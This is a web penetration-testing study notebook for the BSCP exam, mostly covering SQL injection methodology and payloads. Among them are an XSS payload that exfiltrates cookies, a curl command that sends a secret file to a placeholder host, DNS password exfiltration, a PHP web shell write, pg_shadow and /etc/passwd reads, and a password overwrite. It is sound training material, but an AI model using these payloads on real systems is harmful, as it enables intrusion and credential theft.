# WEB Penetration Testing

---

## Table of Contents

**➤ [[#EXAM DAY (BSCP) — read this first|EXAM DAY — read first]]** — first-30-min plan · vuln-by-stage map · time-saver tricks · gotchas · tools

**[[#Recon & Methodology|Recon & Methodology]]**
- [[#Burp Suite Setup|Burp Setup]] · [[#Fingerprinting|Fingerprinting]] · [[#Attack Surface Mapping|Attack Surface Mapping]]

**[[#Injection|Injection]]**
- [[#SQL Injection|SQL Injection]] — [[#Methodology — order of operations|Methodology]] · [[#Context Identification|Context]] · [[#Fingerprinting the DBMS|Fingerprinting]] · [[#Cheat Sheet — syntax by DBMS|Cheat Sheet]] · [[#UNION-based|UNION]] · [[#Examining the Database — metadata navigation|Examining the DB]] · [[#Error-based|Error-based]] · [[#Blind Boolean|Blind Boolean]] · [[#Time-based|Time-based]] · [[#Filter / WAF Bypass|WAF Bypass]] · [[#Stacked UPDATE — modify data (change admin password)|Stacked UPDATE]] · [[#OOB password exfiltration to Collaborator (Oracle, blind)|OOB Exfil]] · [[#PostgreSQL — what you can do with the DB|PostgreSQL Full]] · [[#ORDER BY / sort-parameter injection|ORDER BY]] · [[#SQLMap|SQLMap]] · [[#SQL Injection — Quick Decision Tree|Decision Tree]]
- [[#XXE — XML External Entity|XXE]] — [[#File Read|File Read]] · [[#Blind XXE via OOB (Out-of-Band)|Blind OOB]] · [[#XInclude — when you cannot add a DOCTYPE|XInclude]] · [[#XXE via File Upload|File Upload]] · [[#WAF / Filter Bypass|WAF Bypass]]
- [[#SSTI — Server-Side Template Injection|SSTI]]
- [[#Command Injection|Command Injection]]

**[[#Broken Access Control|Broken Access Control]]**
- [[#IDOR — Insecure Direct Object Reference|IDOR]] · [[#Privilege Escalation|Privilege Escalation]] · [[#Access Control Bypass Techniques|Access Control Bypass]] · [[#Authorization Matrix — Testing Template|Authorization Matrix]]

**[[#Authentication & Session|Authentication & Session]]**
- [[#Authentication Bypass|Auth Bypass]] · [[#JWT Attacks|JWT]] · [[#OAuth Flaws|OAuth]] · [[#Password Reset Flaws|Password Reset]]

**[[#Client-Side Attacks|Client-Side Attacks]]**
- [[#XSS — Cross-Site Scripting|XSS]] · [[#Context breakout & filter-bypass recipes (from practice)|Breakout recipes]] · [[#Clickjacking|Clickjacking]] · [[#CORS Misconfiguration|CORS]] · [[#CSRF — Cross-Site Request Forgery|CSRF]] · [[#Prototype Pollution|Prototype Pollution]]

**[[#Host Header Attacks|Host Header Attacks]]** · **[[#Web Cache Poisoning|Web Cache Poisoning]]**

**[[#Server-Side Attacks|Server-Side Attacks]]**
- [[#SSRF — Server-Side Request Forgery|SSRF]] · [[#Path Traversal / Directory Traversal|Path Traversal]] · [[#File Upload Abuse|File Upload]] · [[#Insecure Deserialization|Deserialization]] — [[#Mental Model — three independent levels of control|Mental Model]] · [[#Magic Methods — the engine|Magic Methods]] · [[#Detection — Format Signatures|Signatures]] · [[#PHP Serialization Format|PHP Format]] · [[#Level 1 — Modifying Object Attributes|L1 Attributes]] · [[#Level 2 — Modifying Data Types|L2 Data Types]] · [[#Level 3 — Abusing Application Functionality|L3 App Func]] · [[#Level 4 — Arbitrary Object Injection (PHP)|L4 Object Injection]] · [[#Level 5 — Pre-built Gadget Chains|L5 Gadget Chains]] · [[#Level 6 — Custom Gadget Chain|L6 Custom Chain]] · [[#PHAR Deserialization — no `unserialize()` required|PHAR]] · [[#Tooling|Tooling]] · [[#Deserialization — Quick Decision Tree|Decision Tree]]

**[[#HTTP Request Smuggling|HTTP Request Smuggling]]**
- [[#Core Mental Model — one connection, two opinions about where a request ends|Mental Model]] · [[#Burp Setup — do this before the first payload|Burp Setup]] · [[#Detection — timing first, it is free|Detection]] · [[#Which variant am I looking at? — the identification algorithm|Identify Variant]] · [[#CL.TE — anatomy|CL.TE]] · [[#TE.CL — anatomy|TE.CL]] · [[#CL.TE vs TE.CL — the root difference|CL.TE vs TE.CL]] · [[#TE.TE — obfuscating the Transfer-Encoding header|TE.TE]] · [[#Exploitation|Exploitation]] · [[#HTTP/2 — why modern stacks are still vulnerable|HTTP/2]] · [[#CL.0 — the single-server variant|CL.0]] · [[#Client-side desync|Client-side Desync]] · [[#Burp Extension — HTTP Request Smuggler|Burp Extension]] · [[#Diagnostics — why your lab is not solving|Diagnostics]] · [[#Severity — what is actually reportable|Severity]] · [[#HTTP Request Smuggling — Quick Decision Tree|Decision Tree]]

**[[#Business Logic Vulnerabilities|Business Logic]]** · **[[#Information Disclosure|Information Disclosure]]** · **[[#Race Conditions|Race Conditions]]**

---

# Recon & Methodology

## Burp Suite Setup

```
Proxy → Intercept off → browse normally → check HTTP History
Target → Site Map → right-click → Add to scope
Filter → Show only in-scope items
```

> Always define scope first — it filters history and prevents polluting it with external requests.

### Extensions (must-have)
```
Logger++          — search across all requests/responses
Param Miner       — discover hidden parameters
Active Scan++     — better active scanner
Turbo Intruder    — fast fuzzing when Intruder is too slow
JWT Editor        — JWT attacks built-in
```

## Fingerprinting

```bash
# Tech stack
whatweb https://<target>
wappalyzer (browser extension)

# Headers — server, X-Powered-By, Set-Cookie (PHPSESSID=PHP, JSESSIONID=Java, ASP.NET_SessionId=.NET)
curl -I https://<target>

# Error pages — go to /doesnotexist → check framework-specific error format
```

## Attack Surface Mapping

```
1. All input fields — text, file upload, hidden params
2. All HTTP methods — GET/POST/PUT/DELETE/PATCH
3. All content types — application/json, application/xml, multipart/form-data
4. All endpoints — check JS files for hidden API routes
5. All headers — User-Agent, Referer, X-Forwarded-For, custom headers
6. All cookies — decode base64, check JWT, check serialized objects
7. File upload features — filename, content-type, file content
```

> Check JS files: `<script src=...>` → open in browser → search for `/api/`, `endpoint`, `fetch(`, `xhr`

---

# EXAM DAY (BSCP) — read this first

**Format:** 2 apps, 3 stages each, 4h, open-book (notes/solutions/LLM allowed, no other people). Proctoring records screen+audio+camera the WHOLE time. Binary: solve both apps = pass. **Only Practitioner-level vulns** — never reach for Expert techniques; if you know the vector but can't build the exploit, cycle Practitioner techniques.

**The flow is always: Initial Access → Root (admin) → File (`/home/carlos/secret`).** Do them in order. The vuln is GUARANTEED in the NEW functionality unlocked by the previous stage (admin vuln is in the admin panel — devs state this). Don't test old functionality.

### First 30 minutes (per app)
```
1. Add both app domains + their SUBDOMAINS to scope.
2. Fire Intruder brute-force auth on BOTH apps (usernames/passwords lists below). Let it run.
3. While it runs, hunt Initial Access:
   - search box      → XSS (try payloads), check reflection context
   - no search box   → homepage: caching headers? DOM sinks?
   - posts           → comment fields (stored XSS)
   - forgot-password → password reset poisoning via Host / X-Forwarded-Host
4. Within 30 min you should have access OR at least the vector.
```

### Vuln-by-stage map (what actually appears)
```
Initial Access : brute force (most common) · XSS · web cache poisoning · CL.TE smuggling · password reset poisoning
Root (admin)   : SQL injection (~100%) · access control (roleid/IDOR brute) · CSRF
File (secret)  : SSTI · path traversal · XXE · OS command injection · (file upload)
```
> You will NOT: get initial access via GraphQL, read a file via CSRF. Each stage has its own vuln classes.

### The skill that decides pass/fail: FAST identification
Most failures = can't tell which vuln is in front of them. Budget **5-7 min to identify**, ~30 min to exploit (~40 min/stage). Stuck >7 min identifying → consult the stage map above and try the next class.

### Time-saver tricks (the recurring exam gotchas)
```
# "Works locally but NOT on victim" (XSS with limited tags/events) → force it via iframe + postMessage:
<iframe src="https://LAB/?search=x<body onmessage=fetch('https://COLLAB',{method:'POST',mode:'no-cors',body:document.cookie});>"
        onload="this.contentWindow.postMessage('x','*')"></iframe>

# Path traversal + keyword filter on "secret" → double-encode path AND encode one char of the word:
..%252f..%252f..%252fhome%252fcarlos%252fsecre%2574        # %2574 = 't'

# SQLi may need to close TWO parens before UNION:
a'))-- -   UNION SELECT NULL,'aaaa',username||'~'||password,NULL,... FROM users

# CSRF with Referer check → remove referrer; use the EXPLOIT-SERVER email, not Collaborator:
<meta name="referrer" content="never">    (+ drop the csrf token param)

# OS cmd injection disguised as SQLi (quote → 500, but it's NOT sqli) → scan the fragment INSIDE the quotes:
"1|curl --data @/home/carlos/secret COLLAB&"

# Signed cookie privesc: keep victim's signed cookie, flip the BODY param username=carlos → username=administrator
# (server validates the cookie signature, not the body) → returns admin cookie.

# Password reset poisoning (initial access, often a blind guess on forgot-password):
POST /forgot-password   Host: EXPLOIT   (or X-Forwarded-Host: EXPLOIT)  → victim clicks → token to you
```

### Gotchas to expect
```
- Exploit works locally, not on victim → iframe/postMessage force; don't waste time on "why".
- There may be 2 active users (one reads email, one opens payloads), not 1.
- Scanner lies: 500-on-quote is NOT always SQLi (can be cmdi). Verify manually.
- Plain-text exploits often fail → obfuscate (Hackvertor): URL/double-URL/HTML-entity/base64.
```

### Tools + extensions (install & know BEFORE the exam)
```
Extensions: HTTP Request Smuggler · Hackvertor · Turbo Intruder · JWT Editor · JSON Web Tokens ·
            Param Miner · Java Deserialization Scanner · Collaborator Everywhere (opt)
Software:   sqlmap (huge time-saver, handles all exam SQLi) · ysoserial
Dictionaries: FORGET rockyou. Use ONLY PortSwigger auth-lab usernames + passwords lists.
Scanning:   learn to scan a SINGLE request / a SINGLE parameter fragment (not full-app scans — no time).
```
> Burp project file is submitted for review (up to a week after) — solve genuinely in Burp.


Vulns

![[Pasted image 20261204233049.png]]

---

# Injection

## SQL Injection

**Where:** any param reaching a query — GET/POST, JSON, `Cookie`, `X-Forwarded-For`, `User-Agent`, `Referer`, XML nodes, GraphQL args. High-value: `?sort=`/`?order=` (→ `ORDER BY`) and `?limit=`/`?offset=` (prepared statements don't protect these).

> Two independent problems, solve in order: **FORM** (payload valid inside the query) then **CHANNEL** (where the result shows: HTML / error / boolean / time / OOB). Prefer deterministic payloads (`administrator'--`, not `' OR 1=1--`).

### Methodology — order of operations

```
1. Detect         →  is there an injection at all?
2. Context        →  string / numeric / identifier / ORDER BY / LIMIT / INSERT
3. Fingerprint    →  which DBMS?  (read the error first — it is free)
4. Form           →  column count, then which column is a string
5. Channel        →  UNION visible? else error / boolean / time / OOB
6. Metadata       →  table names → column names
7. Data           →  extract
```

### Detection

```sql
'           -- single quote → error or changed response
''          -- doubled → should normalize back → compare with original
'||'        -- Oracle/PostgreSQL concat: 'Gif'||'ts' should equal 'Gifts'
-- -        -- comment out the rest of the query
;           -- statement terminator (batched queries — often unsupported)
```

Numeric context needs no quote — probe arithmetic instead:

```sql
?id=2-1     -- returns the record for id=1  → numeric injection confirmed
?id=1+0
```

> Boolean difference = confirmed SQLi even with no error message. Same response to `' AND 1=1-- -`, different to `' AND 1=2-- -` = injection point.

### Context Identification

| Context | Host query | Notes |
|---------|-----------|-------|
| String | `WHERE cat = 'INPUT'` | must close the quote |
| Numeric | `WHERE id = INPUT` | no quote; use arithmetic to confirm |
| `ORDER BY` | `ORDER BY INPUT` | **no UNION possible**; use `ORDER BY (CASE WHEN ... )` |
| `LIMIT` / `OFFSET` | `LIMIT INPUT` | MySQL: `LIMIT 1,1 PROCEDURE ANALYSE()`; often only blind |
| Identifier | `ORDER BY \`INPUT\`` | backtick/bracket escaping, not quotes |
| `INSERT` | `VALUES ('INPUT', ...)` | must balance remaining columns: `', 'x')-- -` |
| Second-order | stored, then used later | payload fires on a **different** request |

> Prepared statements do not parameterise identifiers or `ORDER BY`. Codebases that are otherwise clean are frequently injectable there — a top bug-bounty pattern.

### Fingerprinting the DBMS

**1. Read the error first — it names the DBMS for free.**

```
ORA-01789: query block has incorrect number of result columns   → Oracle
You have an error in your SQL syntax                            → MySQL
Unclosed quotation mark after the character string              → Microsoft SQL Server
ERROR: syntax error at or near                                  → PostgreSQL
```

**2. If errors are hidden — fingerprint by behaviour (costs nothing extra).**

```sql
' UNION SELECT NULL-- -              -- fails
' UNION SELECT NULL FROM dual-- -    -- works   → Oracle, guaranteed
```

| Behaviour | Implication |
|-----------|-------------|
| `FROM dual` required | Oracle (only DBMS where `SELECT` needs a `FROM`) |
| `#` works as comment | MySQL only |
| `--` without trailing space fails | MySQL (needs `-- ` or `#`) |
| `'a'+'b'` concatenates | Microsoft |
| `'a'||'b'` concatenates | Oracle / PostgreSQL |
| `'a' 'b'` concatenates | MySQL |

**3. Only then run the targeted version query.** By this point you know the answer instead of guessing it.

### Cheat Sheet — syntax by DBMS

Source: [PortSwigger SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)

**String concatenation**

| Oracle | Microsoft | PostgreSQL | MySQL |
|---|---|---|---|
| `'foo'\|\|'bar'` | `'foo'+'bar'` | `'foo'\|\|'bar'` | `'foo' 'bar'` (space) or `CONCAT('foo','bar')` |

**Substring** — all are 1-indexed; `(str, 4, 2)` returns 2 chars starting at position 4

| Oracle | Microsoft | PostgreSQL | MySQL |
|---|---|---|---|
| `SUBSTR('foobar',4,2)` | `SUBSTRING('foobar',4,2)` | `SUBSTRING('foobar',4,2)` | `SUBSTRING('foobar',4,2)` |

**Comments**

| Oracle | Microsoft | PostgreSQL | MySQL |
|---|---|---|---|
| `--comment` | `--comment` `/*comment*/` | `--comment` `/*comment*/` | `#comment` `-- comment` (space required) `/*comment*/` |

**Database version**

| Oracle | Microsoft | PostgreSQL | MySQL |
|---|---|---|---|
| `SELECT banner FROM v$version`<br>`SELECT version FROM v$instance` | `SELECT @@version` | `SELECT version()` | `SELECT @@version` |

**Database contents**

| Oracle | Microsoft / PostgreSQL / MySQL |
|---|---|
| `SELECT * FROM all_tables`<br>`SELECT * FROM all_tab_columns WHERE table_name='TABLE'` | `SELECT * FROM information_schema.tables`<br>`SELECT * FROM information_schema.columns WHERE table_name='TABLE'` |

> Oracle stores identifiers **uppercase** by default — `WHERE table_name='USERS_ABC'`, not lowercase.
> SQLite has neither: use `SELECT name,sql FROM sqlite_master WHERE type='table'`.

**Conditional errors** (blind, when the app shows a generic 500 vs 200)

| DBMS | Syntax |
|---|---|
| Oracle | `SELECT CASE WHEN (COND) THEN TO_CHAR(1/0) ELSE NULL END FROM dual` |
| Microsoft | `SELECT CASE WHEN (COND) THEN 1/0 ELSE NULL END` |
| PostgreSQL | `1 = (SELECT CASE WHEN (COND) THEN 1/(SELECT 0) ELSE NULL END)` |
| MySQL | `SELECT IF(COND,(SELECT table_name FROM information_schema.tables),'a')` |

**Extracting data via visible error messages**

| DBMS | Syntax → error text |
|---|---|
| Microsoft | `SELECT 'foo' WHERE 1 = (SELECT 'secret')`<br>→ `Conversion failed when converting the varchar value 'secret' to data type int.` |
| PostgreSQL | `SELECT 'foo' WHERE 1 = CAST((SELECT 'secret') AS int)`<br>→ `invalid input syntax for integer: "secret"` |
| MySQL | `SELECT 'foo' WHERE 1=1 AND EXTRACTVALUE(1,CONCAT(0x5c,(SELECT 'secret')))`<br>→ `XPATH syntax error: '\secret'` |

> Error messages are usually **length-limited** (MySQL `EXTRACTVALUE` ≈ 32 chars). Long values must be paged out with `SUBSTRING(...,1,20)`, `SUBSTRING(...,21,20)`, …

**Batched (stacked) queries**

| Oracle | Microsoft | PostgreSQL | MySQL |
|---|---|---|---|
| **not supported** | `Q1; Q2` | `Q1; Q2` | `Q1; Q2` |

> Support depends on the **driver/API**, not the DBMS. PHP `mysqli_query()` refuses a second statement; Oracle never allows it. Treat `;` as a bonus, never the default — build payloads that graft onto the existing query (`AND`, `||`, subselect) instead.
> Batched queries return no output — even where supported, you still need a blind channel.

**Time delays**

| Oracle | Microsoft | PostgreSQL | MySQL |
|---|---|---|---|
| `dbms_pipe.receive_message(('a'),10)` | `WAITFOR DELAY '0:0:10'` | `SELECT pg_sleep(10)` | `SELECT SLEEP(10)` |

**Conditional time delays**

| DBMS       | Syntax                                                                                            |
| ---------- | ------------------------------------------------------------------------------------------------- |
| Oracle     | `SELECT CASE WHEN (COND) THEN 'a'\|\|dbms_pipe.receive_message(('a'),10) ELSE NULL END FROM dual` |
| Microsoft  | `IF (COND) WAITFOR DELAY '0:0:10'`                                                                |
| PostgreSQL | `SELECT CASE WHEN (COND) THEN pg_sleep(10) ELSE pg_sleep(0) END`                                  |
| MySQL      | `SELECT IF(COND,SLEEP(10),'a')`                                                                   |

**DNS lookup** (Burp Collaborator)

| DBMS                         | Syntax                                                                                                                                                        |
| ---------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Oracle                       | `SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://COLLAB/"> %remote;]>'),'/l') FROM dual` |
| Oracle (legacy, needs privs) | `SELECT UTL_INADDR.get_host_address('COLLAB')`                                                                                                                |
| Microsoft                    | `exec master..xp_dirtree '//COLLAB/a'`                                                                                                                        |
| PostgreSQL                   | `COPY (SELECT '') TO PROGRAM 'nslookup COLLAB'`                                                                                                               |
| MySQL (Windows only)         | `SELECT LOAD_FILE('\\\\COLLAB\\a')`                                                                                                                           |

**DNS lookup with data exfiltration**

| DBMS       | Syntax                                                                                                                                                                                      |
| ---------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Oracle     | `SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'\|\|(SELECT YOUR-QUERY)\|\|'.COLLAB/"> %remote;]>'),'/l') FROM dual` |
| Microsoft  | `declare @p varchar(1024);set @p=(SELECT YOUR-QUERY);exec('master..xp_dirtree "//'+@p+'.COLLAB/a"')`                                                                                        |
| MySQL      | `SELECT YOUR-QUERY INTO OUTFILE '\\\\COLLAB\\a'`                                                                                                                                            |
| PostgreSQL | requires a `plpgsql` function — see cheat sheet                                                                                                                                             |

> DNS labels are max 63 chars and the exfiltrated value must be DNS-safe. Hex- or base32-encode, and page long values with `SUBSTRING`.

### UNION-based

**Step 1 — column count.** Two methods, different signals:

```sql
' ORDER BY 1-- -
' ORDER BY 2-- -     -- increment until error → count = last working N
```
```sql
' UNION SELECT NULL-- -
' UNION SELECT NULL,NULL-- -     -- increment until success
```

| | `ORDER BY N` | `UNION SELECT NULL,...` |
|---|---|---|
| Signal | **negative** (error appears) | **positive** (extra blank row appears) |
| Needs DBMS known | no (`FROM dual` not required) | yes on Oracle |
| Works when errors are suppressed | **no — goes blind** | **yes — content changes** |

> `ORDER BY` is the faster first pass; `UNION NULL` is what still works when the app swallows errors behind a generic 200.
> `NULL` is used because it is type-compatible with every column type.

**Step 2 — find the string column** (the output channel):

```sql
' UNION SELECT 'abc',NULL-- -
' UNION SELECT NULL,'abc'-- -    -- move 'abc' across positions, watch the HTML
```

**Step 3 — extract.** Only now do table/column names matter.

```sql
' UNION SELECT username, password FROM users-- -
```

**Retrieving multiple values in one column** — when only a single column renders:

```sql
' UNION SELECT username||'~'||password,NULL FROM users-- -            -- Oracle/PostgreSQL
' UNION SELECT CONCAT(username,'~',password),NULL FROM users-- -      -- MySQL
' UNION SELECT username+'~'+password,NULL FROM users-- -              -- Microsoft
```

> Always use a separator that cannot appear in the data (`~`, `::`) or you cannot tell where one field ends.

**Retrieving multiple ROWS in one cell** — when the page renders only one row, aggregate every row into a single string so one request dumps the whole table (combine with the column trick above):

```sql
-- PostgreSQL
' UNION SELECT NULL,string_agg(username||'~'||password, E'\n') FROM users-- -
-- MySQL  (default group_concat cap is 1024 chars — raise it first if truncated)
' UNION SELECT NULL,group_concat(username,'~',password SEPARATOR '\n') FROM users-- -
-- Microsoft SQL Server 2017+
' UNION SELECT NULL,string_agg(username+'~'+password, char(10)) FROM users-- -
-- Oracle
' UNION SELECT NULL,LISTAGG(username||'~'||password, chr(10)) WITHIN GROUP (ORDER BY username) FROM users-- -
```

> MySQL truncation fix: `SET SESSION group_concat_max_len=1000000;` (needs stacked queries) — otherwise page the rows with `LIMIT n,1` / `OFFSET`.
> **Escalation goal:** extract `administrator`'s password → log in through the normal login form → open the admin panel → delete the target user (`carlos`). That's the Stage-1 win; don't over-engineer once you have the creds.

### Examining the Database — metadata navigation

`information_schema` is part of the SQL standard: the database describing itself. `SELECT` on it is almost never revoked, because ORMs, migrations, GUI clients and IDE autocomplete all depend on it — a structural reason, not one admin's oversight.

**Non-Oracle chain:**

```sql
-- tables
' UNION SELECT table_name,NULL FROM information_schema.tables-- -

-- columns  (grab both names in one request when you have 2 output columns)
' UNION SELECT table_name,column_name FROM information_schema.columns
  WHERE table_name LIKE '%user%'-- -

-- data
' UNION SELECT username_xxx,password_yyy FROM users_zzz-- -
```

**UNION data extraction returns 500 — debug ladder (non-Oracle).** A structural `UNION SELECT NULL,'test'` works but `... password FROM users ...` throws 500 ⇒ column count/types are fine; a **referenced object name is wrong** (randomised table/column) or you picked the wrong output column. Run in order, watch where 200 flips to 500:

```sql
-- 1. skeleton still good?  200 + 'test' shown = structure OK
' UNION SELECT NULL,'test'-- -
-- 2. table exists?  500 here = wrong/randomised table name → enumerate (step 4)
' UNION SELECT NULL,'x' FROM users-- -
-- 3. column exists?  200 at step 2 but 500 here = wrong column name
' UNION SELECT NULL,username FROM users-- -
-- 4. recover the REAL names, then extract
' UNION SELECT NULL,string_agg(table_name,',')  FROM information_schema.tables  WHERE table_schema='public'-- -
' UNION SELECT NULL,string_agg(column_name,',') FROM information_schema.columns WHERE table_name='users_xxxx'-- -
' UNION SELECT NULL,password_yyyy FROM users_xxxx WHERE username_zzzz='administrator'-- -
```

> Other 500 causes when steps 1–3 pass: **wrong output column** — the page may render col 1, not col 2 (`' UNION SELECT password,NULL FROM users-- -`); or the lab wants **both** values (`' UNION SELECT username,password FROM users-- -`). Always run these in **Burp Repeater**, not the browser bar — a PostgreSQL 500 body usually names the fault outright (`relation "users" does not exist`, `column "password" does not exist`).

**Oracle chain (same shape, different objects):**

```sql
' UNION SELECT table_name,NULL FROM all_tables-- -
' UNION SELECT table_name,column_name FROM all_tab_columns WHERE table_name='USERS_ZZZ'-- -
' UNION SELECT USERNAME_XXX,PASSWORD_YYY FROM USERS_ZZZ-- -
```

**Filter, or you drown in system tables:**

```sql
WHERE table_schema='public'        -- PostgreSQL: user tables only
WHERE table_schema=database()      -- MySQL: current DB only
WHERE table_name LIKE '%user%'     -- targeted search
WHERE owner NOT IN ('SYS','SYSTEM')  -- Oracle
```

> PortSwigger randomises table/column names (`users_kxwbfr`, `password_zvrndp`) precisely so the metadata steps cannot be skipped by guessing. Real targets are the same — you will not guess the schema.

### Error-based

```sql
-- MySQL
' AND extractvalue(1,concat(0x7e,(SELECT database())))-- -
' AND updatexml(1,concat(0x7e,(SELECT user())),1)-- -

-- Microsoft
' AND 1=convert(int,(SELECT @@version))-- -
' AND 1=convert(int,(SELECT TOP 1 table_name FROM information_schema.tables))-- -

-- PostgreSQL
' AND 1=CAST((SELECT version()) AS int)-- -

-- Oracle
' AND 1=CAST((SELECT banner FROM v$version WHERE ROWNUM=1) AS int)-- -
```

> Output is truncated — page long values with `SUBSTRING`/`SUBSTR`.

### Blind Boolean

```sql
' AND 1=1-- -    -- TRUE  → normal response
' AND 1=2-- -    -- FALSE → different response
```

Pin down what "different" means **before** automating: response length, a specific string ("Welcome back"), status code, redirect. That predicate is what the whole extraction rests on.

> **AND vs OR — the oracle needs the base row to actually match.** `payload' AND <cond>` only toggles if the original query already returns a row. In a TrackingId-cookie oracle, `AND '1'='1'` → no "Welcome back" while `OR '1'='1'` → "Welcome back" means **your TrackingId doesn't match a stored row**, so `AND` is always false.
> - **`AND` method** → use your **real, unmodified** TrackingId (must exist in the table): `<realID>' AND <cond>-- -`.
> - **`OR` method** (works with a bogus id) → `xyz' OR <cond>-- -`. TRUE cond → `OR true` returns all rows → "Welcome back"; FALSE → needs `trackingId='xyz'` which doesn't exist → no row. **Keep the id bogus** — a real id makes the left side always true and the oracle always reads "Welcome back".
> Sanity check both paths first: `xyz' OR 1=1-- -` (TRUE) vs `xyz' OR 1=2-- -` (FALSE) must differ.

```sql
-- length first — otherwise you don't know when to stop
' AND (SELECT LENGTH(password) FROM users WHERE username='administrator')>19-- -

-- then char by char
' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a'-- -

-- binary search: 7 requests per char instead of ~62
' AND (SELECT ASCII(SUBSTRING(password,1,1)) FROM users WHERE username='administrator')>109-- -
```

**Automation — ffuf clusterbomb (position × character):**

```bash
seq 1 20 > /tmp/pos.txt
echo {a..z} {0..9} | tr ' ' '\n' > /tmp/chars.txt

ffuf -u 'https://TARGET/' \
  -b "TrackingId=xyz' AND (SELECT SUBSTRING(password,POSW,1) FROM users WHERE username='administrator')='CHARW'-- -; session=SESS" \
  -w /tmp/pos.txt:POSW -w /tmp/chars.txt:CHARW \
  -mode clusterbomb -mr "Welcome back" -t 40
```

> ffuf has **no response-time filter** — it covers boolean-based fine, but time-based needs a script.

### Time-based

```sql
-- MySQL
' AND (SELECT SLEEP(10))-- -
' AND IF((SELECT SUBSTRING(password,1,1) FROM users)='a',SLEEP(10),0)-- -

-- Microsoft
'; IF (1=1) WAITFOR DELAY '0:0:10'-- -

-- PostgreSQL   (no stacked queries needed — graft with ||)
'||(SELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END)-- -
'||(SELECT CASE WHEN (SUBSTRING(password,1,1)='a') THEN pg_sleep(10) ELSE pg_sleep(0) END
    FROM users WHERE username='administrator')-- -

-- Oracle
'||(SELECT CASE WHEN (1=1) THEN 'a'||dbms_pipe.receive_message(('a'),10) ELSE NULL END FROM dual)-- -
```

> Use 10s, not 5s — network jitter and lab latency produce false positives at 5s. Confirm every hit with a repeat request.
> Time-based is the slowest channel. Reach for it only after error/boolean/OOB are ruled out.

### Filter / WAF Bypass

```sql
-- keyword filtering
UNION → UnIoN, UNunionION (nested, survives naive strip-once filters)
SELECT → SEL/**/ECT, SE%00LECT

-- whitespace blocked
UNION/**/SELECT      /**/  → space
UNION(SELECT(1))     parentheses instead of spaces
%0a %0d %09 %a0      newline/tab/vertical-tab as whitespace

-- quotes blocked → use hex or CHAR()
'administrator' → 0x61646d696e6973747261746f72        (MySQL)
                → CHAR(97,100,109,105,110)             (MySQL/Microsoft)
                → CHR(97)||CHR(100)                    (Oracle/PostgreSQL)

-- comparison blocked
=  → LIKE, BETWEEN, IN
>  → NOT BETWEEN 0 AND x
```

**XML encoding bypass** — when input travels inside an XML body, the XML parser decodes entities *before* the WAF-inspected string reaches SQL:

```xml
<storeId>1 &#x55;NION &#x53;ELECT NULL</storeId>
```
Hex entities (`&#x55;` = `U`) are decoded by the XML parser, so the WAF never sees the keyword `UNION`. Burp extension: **Hackvertor** (`<@hex_entities>...<@/hex_entities>`).

### Stacked UPDATE — modify data (change admin password)

When the driver allows stacked queries (PostgreSQL, MSSQL — confirm first), run a second statement to overwrite the admin password:

```sql
-- confirm stacked queries are allowed (if it sleeps, stacked is on)
'; SELECT pg_sleep(3)-- -
-- change the admin password directly
'; UPDATE users SET password='hacked123' WHERE username='administrator'-- -
```

> Prefer EXTRACTING the plaintext and logging in. Writing a plaintext value breaks login if passwords are hashed. Oracle never allows stacked queries; MySQL (mysqli) usually does not.

### OOB password exfiltration to Collaborator (Oracle, blind)

No visible output? Embed the subquery in a DNS hostname so the value comes back as a subdomain label in Collaborator:

```sql
'+UNION+SELECT+EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.COLLAB/"> %remote;]>'),'/l')+FROM+dual-- -
```

> Keep the leading dot before COLLAB so the password is its own DNS label. URL-encode before sending. Read the password as the left-most label in the Collaborator DNS interaction. One label max 63 chars. Oracle only (EXTRACTVALUE/xmltype/dual); for PostgreSQL/MSSQL/MySQL OOB see the DNS-lookup table above.

### SQLMap

```bash
# Basic
sqlmap -u "https://TARGET/page?id=1" --dbs

# POST
sqlmap -u "https://TARGET/login" --data="user=a&pass=b" --dbs

# From a Burp request file  ← preferred: keeps headers, cookies, content-type
sqlmap -r /tmp/request.txt --dbs

# Mark the injection point explicitly with *
sqlmap -u "https://TARGET/" --cookie="TrackingId=abc*" --dbs

# Dump
sqlmap -r /tmp/request.txt -D <db> -T <table> --dump

# Blind only / crank aggression
sqlmap -r /tmp/request.txt --technique=T --level=5 --risk=3

# WAF bypass
sqlmap -r /tmp/request.txt --tamper=space2comment,between --random-agent
```

> **Not allowed in the BSCP exam and banned by most bug bounty programs.** Learn the manual chain; use sqlmap only where explicitly permitted.

### PostgreSQL — what you can do with the DB

Full escalation ladder from a confirmed PostgreSQL injection. Many file/RCE steps need the `postgres` superuser — check first.

**Fingerprint / enumerate**
```sql
SELECT version();                         -- PostgreSQL x.y ...
SELECT current_user;                      -- current role
SELECT current_database();                -- current DB
SELECT current_setting('is_superuser');   -- 'on' = superuser (unlocks file/RCE)
SELECT string_agg(datname, ',') FROM pg_database;              -- all databases
SELECT string_agg(schema_name, ',') FROM information_schema.schemata;
SELECT string_agg(table_name, ',') FROM information_schema.tables WHERE table_schema='public';
SELECT string_agg(column_name, ',') FROM information_schema.columns WHERE table_name='users';
SELECT string_agg(rolname, ',') FROM pg_roles;                -- all roles
```

**Dump data fast** (one row, no paging)
```sql
SELECT string_agg(username || ':' || password, ', ') FROM users;
```

**Password hashes** (superuser)
```sql
SELECT string_agg(usename || ':' || passwd, ', ') FROM pg_shadow;   -- md5<hash> or SCRAM
```

**File read**
```sql
SELECT pg_read_file('/etc/passwd');                 -- needs pg_read_server_files / superuser
SELECT pg_read_file('/home/carlos/secret', 0, 200);
-- COPY-based (superuser): load file into a table, then select it
CREATE TABLE f(t text); COPY f FROM '/etc/passwd'; SELECT string_agg(t, E'\n') FROM f;
```

**File write / web shell** (superuser)
```sql
COPY (SELECT '<?php system($_GET[c]); ?>') TO '/var/www/html/shell.php';
-- then: /shell.php?c=cat /home/carlos/secret
```

**RCE — `COPY ... FROM PROGRAM`** (PostgreSQL 9.3+, superuser) — the big one
```sql
